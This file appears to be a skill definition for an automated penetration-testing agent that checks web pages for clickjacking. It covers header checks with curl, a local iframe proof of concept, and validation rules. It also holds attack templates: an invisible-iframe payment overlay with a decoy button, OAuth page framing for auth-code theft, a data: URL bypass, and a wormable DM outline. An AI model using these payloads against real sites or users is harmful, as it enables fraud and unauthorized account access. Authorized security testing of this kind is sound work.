---
skill_id: skill.family.clickjacking
name: Clickjacking
version: 1.1.0
category: vulnerability_testing
family_id: clickjacking
phase_ids:
- P05
- P12
status: approved
supported_target_types:
- url
- subdomain
- domain
risk_level: medium
noise_level: medium
requires_authorization: true
required_tools:
- nuclei-clickjacking
optional_tools:
- curl-headers
- whatweb
fallback_tools:
- curl-headers
- whatweb
evidence_required:
- request_response_pair
- validation_signal
exit_criteria:
  minimum_tools_attempted: 1
  minimum_evidence_items: 1
  validator_required: true
retry_policy:
  max_attempts: 2
  change_payload_on_retry: true
attack_chain_opportunities: []
allowed_execution_modes:
- safe_validation
- controlled_pentest
safety_rules:
  destructive_payloads_allowed: false
  scope_guard_required: true
legacy_skill_ids:
- skill.vuln.clickjacking
aliases:
- clickjacking
- click jacking
- x-frame-options
- frame-ancestors
source_report_ids: []
changelog:
- version: 1.0.0
  date: '2026-11-24'
  change: Unificação na família canônica clickjacking (skill.family.*), derivada de test_families.py
  requires_human_review: false
---
# Objective

Clickjacking — Página sensível emoldurável: ausência de X-Frame-Options/frame-ancestors com ação de estado.

Família canônica `clickjacking` (registro: `backend/app/services/test_families.py`).
IDs legados que creditam esta família: `skill.vuln.clickjacking`.

# When To Use

- Fase(s) primária(s): P05
- Fases relacionadas: P05, P12
- Gatilhos/aliases: clickjacking, click jacking, x-frame-options, frame-ancestors

# Preconditions

- Superfície correspondente descoberta nas fases de recon (P01–P09)
- Autorização de teste ativo conforme `safety_rules`
- Ferramentas da família disponíveis no runner: `nuclei-clickjacking`

# Execution Strategy

1. checar X-Frame-Options e CSP frame-ancestors na página da ação sensível
2. PoC: HTML local com iframe da página — sem interação de terceiros

# Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| nuclei-clickjacking | templates de framing | stage 1 |

# Payload Candidates

- Ver técnicas manuais acima; probes ativos usam payloads do pack operacional.

# Expected Evidence

| Evidence Type | Description | Required |
|--------------|-------------|---------|
- strong: página com ação de estado emoldurável (headers ausentes)
- weak: página estática sem ação sensível emoldurável

Política de evidência: clickjacking: sem ação de estado na página = informational

# Validation Logic

- **Sinal de confirmação**: Página sensível emoldurável: ausência de X-Frame-Options/frame-ancestors com ação de estado.
- **Método seguro**: Inspeção de headers + PoC iframe estático local.
- **Ferramentas de confirmação**: `nuclei-clickjacking`, `curl-headers`

Status: `validated` somente com o sinal forte; evidência fraca = `candidate`;
ausência de superfície = `not_applicable` (nunca silêncio).

# Retry Strategy

- Tentativa 1: ferramenta primária da família
- Tentativa 2: fallback com encoding/payload alternativo (ver pack operacional)

# Post-Execution Updates

```json
{
  "cross_phase_memory.clickjacking": ["<achados da família>"],
  "phase_ledger.<fase>.status": "completed|partial|blocked",
  "family": "clickjacking"
}
```

# Changelog

### 1.1.0
- Consolidado o conteúdo detalhado das skills legadas (skill.vuln.clickjacking) nesta família.

### 1.0.0
- Source: unificação de nomenclatura (skill.family.*) — registro canônico de famílias
- Approved by: platform
- Approved at: 2026-11-24T00:00:00Z

## Técnicas Detalhadas (Consolidado das Skills Legadas)

### skill.vuln.clickjacking — Clickjacking Risk Validation

> Fonte: `skills/vulnerability_testing/clickjacking.md` (superseded_by skill.family.clickjacking)

### Objective

Assess clickjacking risk by validating whether sensitive pages can be framed due to missing or ineffective anti-frame controls. Severity depends entirely on context: a page with a sensitive action (password change, OAuth authorization, data deletion) that can be framed is a valid finding. Missing headers on an inert public page is informational only.

### When To Use

Use when reports or memory mention:
- Missing `X-Frame-Options` header on sensitive pages
- Missing `frame-ancestors` in `Content-Security-Policy`
- OAuth authorization page that can be iframed (double-clickjacking)
- Admin actions accessible via iframe (settings, delete account)
- Self-XSS + clickjacking escalation chain
- Data URL bypass for iframe embedding
- "Wormable clickjacking" on social-action pages

### Preconditions

- Page is in authorized scope.
- Page has a meaningful user action or sensitive context.
- Validation is local and does not involve real users.

### Offensive Reasoning

- O que essa descoberta pode permitir? UI redress: trick an authenticated user into performing unintended sensitive actions.
- Isso pode gerar pivo? Yes, when combined with CSRF or weak confirmation flows.
- Isso pode expor credenciais? Not directly; it supports tricking users into unsafe actions.
- Isso pode aumentar superficie? It reveals missing browser-side hardening.
- Isso pode virar attack path? Yes, if a framed page can trigger sensitive state changes (password reset, OAuth grant, data export).

Common HackerOne clickjacking patterns (TOPCLICKJACKING):
- **Double clickjacking on OAuth**: `/oauth/authorize` page is frameable → attacker positions transparent iframe over a "Click to Continue" button → victim unknowingly grants OAuth access.
- **Self-XSS + clickjacking**: Self-XSS input field is frameable → attacker trick-clicks victim into typing XSS payload → escalates to full XSS.
- **Data URL bypass**: `iframe src="data:text/html,<iframe src='https://target.com/admin'>"` bypasses basic domain check on allowlist implementations.
- **Wormable social action**: Frameable "like", "share", "follow" button → mass action without consent.
- **Admin action framing**: Admin delete/approve actions frameable → attacker tricks admin into destructive action.

### Execution Strategy

**HOW to check anti-framing headers:**
```bash
### Step 1: Check X-Frame-Options and CSP on target page
curl -sI "https://target.com/settings" | grep -iE "x-frame-options|content-security-policy"
### Expected protective headers:
### X-Frame-Options: DENY
### X-Frame-Options: SAMEORIGIN
### Content-Security-Policy: ...frame-ancestors 'none'...
### Content-Security-Policy: ...frame-ancestors 'self'...

### Missing or permissive:
### X-Frame-Options: ALLOWALL
### No X-Frame-Options header
### CSP present but no frame-ancestors directive
```

**HOW to test multiple sensitive pages:**
```bash
### Check anti-frame headers across sensitive endpoints
for path in "/settings" "/account/delete" "/admin" \
            "/oauth/authorize" "/payment" "/password/reset"; do
  result=$(curl -sI "https://target.com$path" | grep -iE "x-frame-options|frame-ancestors")
  echo "$path: ${result:-MISSING}"
done
```

**HOW to confirm the page is actually frameable (local PoC):**
```html
<!-- Save as clickjacking_test.html — open ONLY in local browser (localhost) -->
<!-- DO NOT host on external server or send to real users -->
<html>
<body>
<h2>Clickjacking Test — Local Only</h2>
<iframe src="https://target.com/settings"
  style="width:800px;height:600px;opacity:0.5;border:2px solid red;">
</iframe>
<p>If the page loads above: clickjacking is possible</p>
</body>
</html>
```

**HOW to test OAuth double-clickjacking:**
```bash
### Check if OAuth authorization page is frameable
curl -sI "https://target.com/oauth/authorize?client_id=TEST&response_type=code" \
  | grep -iE "x-frame-options|frame-ancestors"
### If no frame-ancestors or X-Frame-Options: DENY → OAuth page is frameable
### Double-clickjacking: first click dismisses popup, second click approves OAuth
```

**HOW to test data URL iframe bypass:**
```html
<!-- Some X-Frame-Options implementations only check direct parent; data URLs bypass this -->
<iframe src="data:text/html,<iframe src='https://target.com/settings'></iframe>">
</iframe>
<!-- If inner iframe loads: data URL bypass works -->
```

**HOW to check authenticated vs unauthenticated pages:**
```bash
### Authenticated sensitive page
curl -sI "https://target.com/account/settings" \
  -H "Cookie: session=TEST_SESSION" \
  | grep -iE "x-frame-options|frame-ancestors"

### Same page without auth (should redirect to login)
curl -sI "https://target.com/account/settings" \
  | grep -iE "x-frame-options|location"
```

### Tool Mapping

- curl-headers: collect frame-related headers.
- nuclei: optional template validation for header misconfiguration.
- curl: capture full response when header-only data is insufficient.
- manual_http_probe: fallback for authenticated browser-only pages.

### Payload Candidates

- Local iframe PoC page (for reporting, never hosted externally).
- Header comparison across public, authenticated, and admin pages.
- Data URL iframe to test indirect framing bypass.
- Transparent overlay PoC to demonstrate double-clickjacking.

### MCP Execution Requirements

Compile a Tool Plan for `curl-headers` via MCP. Expected evidence must include raw headers and page sensitivity classification for all tested pages.

### Expected Evidence

For each tested page:

- `page_url_and_context`: which page, what action it contains, why it's sensitive.
- `x_frame_options_value`: header value or "ABSENT".
- `csp_frame_ancestors`: directive value or "ABSENT/NOT_SET".
- `frameable_confirmation`: result of local iframe test (loads / blocked / partial).
- `sensitivity_classification`: what unintended action could be triggered via framing.
- `bypass_technique`: if framing was blocked but a data URL or sandbox bypass exists.

**HOW to classify sensitivity:**
- **Critical**: OAuth authorization page, account deletion, password change, payment action.
- **High**: Admin actions, privilege escalation buttons, data export triggers.
- **Medium**: Profile settings, preference changes.
- **Informational**: Public marketing page, static content, read-only views.

**HOW to confirm X-Frame-Options is ineffective:**
```bash
### If X-Frame-Options is ALLOWALL or has wrong casing:
curl -sI "https://target.com/settings" | grep -i "x-frame-options"
### X-Frame-Options: ALLOWALL → no protection
### X-Frame-Options: ALLOW-FROM https://example.com → specific allow (check if too permissive)

### Check if CSP frame-ancestors overrides X-Frame-Options (CSP takes precedence in modern browsers)
curl -sI "https://target.com/settings" | grep -i "content-security-policy" | grep "frame-ancestors"
```

### Validation Logic

**HOW to validate — step by step:**

1. **Check headers on the target page**: `X-Frame-Options` and `CSP frame-ancestors`.
2. **Classify page sensitivity**: Does the page contain a sensitive action (see sensitivity classification above)?
3. **Test frameability**: Create local iframe PoC and confirm the page loads in the frame.
4. **Check bypass possibilities**: Data URL bypass, sandbox attribute workaround.
5. **Score impact**: Only `validated` if BOTH missing headers AND sensitive action are present.

Status decisions:
- `validated`: Page is frameable (confirmed via local iframe) AND contains a sensitive action (OAuth, password change, admin action). Missing headers alone on inert content is informational.
- `partial`: Page is frameable but action is low-sensitivity (read-only view) OR headers are present but a partial bypass exists (data URL works on some browsers).
- `informational`: Missing headers on public non-sensitive page. Document but do not report as actionable vulnerability.
- `blocked`: Page requires MFA or complex auth that cannot be reproduced locally.

**Note on modern browsers**: Chrome and Firefox block X-Frame-Options: DENY frames client-side. Safari may behave differently. CSP `frame-ancestors` is the modern standard; X-Frame-Options is legacy but still widely respected.

### Retry Strategy

Retry on authenticated variant, canonical URL and HTTPS endpoint. Do not create social engineering pages or host external clickjacking demonstrations.

#### reddelexc Techniques (2.1.0)

##### `data:` URL Iframe Bypass (Flickr pattern)
Some browsers allowed `data:` URLs to bypass X-Frame-Options in legacy mode:
```html
<iframe src="data:text/html,<iframe src='https://target.com/sensitive-page'></iframe>">
```
Modern browsers block this, but test in IE11/Edge Legacy for enterprise targets.

##### Payment/Donation Page Clickjacking → Financial Fraud
High-severity clickjacking targets: payment confirmation pages, transfer confirmation, donation submit.
```html
<!-- iframe over fake "download button" -->
<style>
  iframe { opacity: 0.01; position: absolute; top: 0; left: 0; width: 600px; height: 600px; }
  .decoy { position: absolute; top: 250px; left: 150px; }
</style>
<iframe src="https://target.com/payment/confirm?amount=100&to=attacker"></iframe>
<button class="decoy">Download Free Movie</button>
```

##### Link Truncation → Wormable Clickjacking (Twitter DM viral attack)
```
1. Craft a URL that when truncated in the UI shows a safe domain
   https://safe-looking-url.com/very/long/path/that/gets/truncated...
   but the actual link goes to: https://safe-looking-url.com/xss-payload
2. When the victim clicks the truncated displayed URL in a DM/post → XSS/redirect
3. XSS auto-sends the same DM to all followers → viral spread
```

##### OAuth Page Framing → Silent Auth Code Theft
```html
<!-- Frame the OAuth authorization page (if not protected by X-Frame-Options) -->
<iframe id="oauth" src="https://target.com/oauth/authorize?client_id=X&response_type=code&redirect_uri=Y">
</iframe>
<!-- When victim clicks "Authorize" button inside iframe → auth code sent to attacker redirect_uri -->
```

### Chaining Opportunities

- Clickjacking + CSRF → double-confirm sensitive action without token.
- Clickjacking + OAuth → unauthorized application authorization.
- Clickjacking + self-XSS → escalate self-XSS to reflective XSS.
- Clickjacking + weak confirmation → admin-only destructive action.

### False Positive Controls

- Confirm page can actually be framed (local iframe test).
- Confirm no effective CSP `frame-ancestors` directive.
- Confirm affected page has sensitive action or trust context.
- Do not report missing X-Frame-Options on login redirect pages (only the post-login destination matters).

### Post-Execution Updates

Update memory with header policy, affected page context and risk classification.

#### Changelog

##### 2.1.0
- Source: reddelexc/hackerone-reports
- Change type: technique_enrichment
- Added: data: URL iframe bypass (Flickr), payment page fraud PoC, link truncation viral attack (Twitter), OAuth page framing from reddelexc TOPCLICKJACKING.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: major_improvement
- Added learning: Double clickjacking on OAuth, self-XSS + clickjacking escalation, data URL bypass, wormable clickjacking pattern, sensitivity classification from TOPCLICKJACKING.
- Added: curl header check commands, local PoC HTML, sensitivity classification table, HOW to confirm vs false positive.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z

##### 1.0.0
- Source: gist-risk-coverage-2026-05-20
- Change type: initial_skill
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z
